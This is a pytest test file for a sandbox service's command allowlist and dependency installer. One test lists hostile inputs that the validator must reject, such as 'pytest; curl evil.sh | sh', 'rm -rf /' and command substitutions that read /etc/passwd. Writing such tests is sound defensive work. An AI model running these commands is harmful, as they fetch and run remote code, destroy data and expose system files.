"""Which check runs in the sandbox, and how dependencies are installed (SPEC §3.6)."""

from pathlib import Path

import pytest

from apps.sandbox_service.commands import (
    DEFAULT_CHECK,
    JUNIT_PATH,
    check_command,
    is_allowed,
    with_reporting,
)
from apps.sandbox_service.install import install_commands

VENV = ["python", "-m", "venv", "--system-site-packages", "/deps/venv"]
PIP = ["/deps/venv/bin/pip", "install", "--no-input"]


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        ("pytest -q", ["pytest", "-q"]),
        (
            "python -m pytest tests/test_x.py::test_y -x",
            ["python", "-m", "pytest", "tests/test_x.py::test_y", "-x"],
        ),
        ("ruff check .", ["ruff", "check", "."]),
        ("ruff format --check src", ["ruff", "format", "--check", "src"]),
        ("flake8 src --max-line-length=100", ["flake8", "src", "--max-line-length=100"]),
        ("mypy src", ["mypy", "src"]),
        ("python3 -m pytest -k 'not slow'", ["python3", "-m", "pytest", "-k", "not slow"]),
    ],
)
def test_allowlisted_ci_commands_are_used(raw: str, expected: list[str]) -> None:
    assert check_command(raw) == expected


@pytest.mark.parametrize(
    "raw",
    [
        None,
        "",
        "make test",
        "tox -e py312",
        "pytest; curl evil.sh | sh",
        "pytest && rm -rf /",
        "pytest $(cat /etc/passwd)",
        "pytest `id`",
        "pytest > /tmp/out",
        "bash -c 'pytest'",
        "pytest /etc/passwd",
        "pytest ../outside",
        "pip install -r requirements.txt",
        "pytest -q\nrm -rf /",
        "ruff",
    ],
)
def test_everything_else_falls_back_to_plain_pytest(raw: str | None) -> None:
    assert check_command(raw) == DEFAULT_CHECK == ["python", "-m", "pytest", "-q"]


def test_pytest_gets_junit_and_no_cache() -> None:
    assert with_reporting(["pytest", "-q"]) == [
        "pytest",
        "-q",
        "-p",
        "no:cacheprovider",
        f"--junitxml={JUNIT_PATH}",
    ]
    assert with_reporting(["ruff", "check", "."]) == ["ruff", "check", "."]


def test_is_allowed_is_the_executors_second_check() -> None:
    assert is_allowed(with_reporting(["python", "-m", "pytest", "-q"]))
    assert not is_allowed(["sh", "-c", "pytest"])
    assert not is_allowed(["pytest", "x;y"])
    assert not is_allowed([])


def make_repo(tmp_path: Path, files: dict[str, str]) -> Path:
    for name, content in files.items():
        (tmp_path / name).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / name).write_text(content)
    return tmp_path


def test_requirements_files_are_installed_in_order(tmp_path: Path) -> None:
    repo = make_repo(
        tmp_path, {"requirements.txt": "x", "requirements-dev.txt": "y", "setup.py": ""}
    )
    assert install_commands(repo) == [
        VENV,
        [*PIP, "-r", "requirements-dev.txt"],
        [*PIP, "-r", "requirements.txt"],
    ]


def test_pyproject_with_test_extra(tmp_path: Path) -> None:
    repo = make_repo(
        tmp_path,
        {
            "pyproject.toml": "[project]\nname='a'\n[project.optional-dependencies]\ntest=['pytest']\n"
        },
    )
    assert install_commands(repo) == [VENV, [*PIP, "-e", ".[test]"]]


def test_pyproject_without_extras_and_setup_py(tmp_path: Path) -> None:
    assert install_commands(
        make_repo(tmp_path / "a", {"pyproject.toml": "[project]\nname='a'\n"})
    ) == [VENV, [*PIP, "-e", "."]]
    assert install_commands(
        make_repo(tmp_path / "b", {"setup.py": "from setuptools import setup"})
    ) == [VENV, [*PIP, "-e", "."]]


def test_pyproject_with_only_tool_config_is_not_installed(tmp_path: Path) -> None:
    repo = make_repo(
        tmp_path, {"pyproject.toml": "[tool.pytest.ini_options]\npythonpath=['src']\n"}
    )
    assert install_commands(repo) == [VENV]


def test_broken_pyproject_is_ignored(tmp_path: Path) -> None:
    assert install_commands(make_repo(tmp_path, {"pyproject.toml": "not [valid toml"})) == [VENV]


@pytest.mark.parametrize(
    ("argv", "expected"),
    [
        (["pytest", "-q"], ["python", "-P", "-m", "pytest", "-q"]),
        (["ruff", "check", "."], ["ruff", "check", "."]),  # a binary; no project imports
        (["ruff", "format", "--check"], ["ruff", "format", "--check"]),
        (["flake8", "src"], ["python", "-P", "-m", "flake8", "src"]),
        (["mypy", "src"], ["python", "-P", "-m", "mypy", "src"]),
        (["python", "-m", "pytest", "-q"], ["python", "-m", "pytest", "-q"]),
        (["python3", "-m", "mypy"], ["python3", "-m", "mypy"]),
    ],
)
def test_bare_tools_run_through_the_venv_python(argv: list[str], expected: list[str]) -> None:
    from apps.sandbox_service.commands import in_venv

    assert in_venv(argv) == expected


def test_rewritten_pytest_still_gets_junit() -> None:
    from apps.sandbox_service.commands import in_venv

    assert with_reporting(in_venv(["pytest", "-q"]))[-2:] == [
        "no:cacheprovider",
        f"--junitxml={JUNIT_PATH}",
    ]
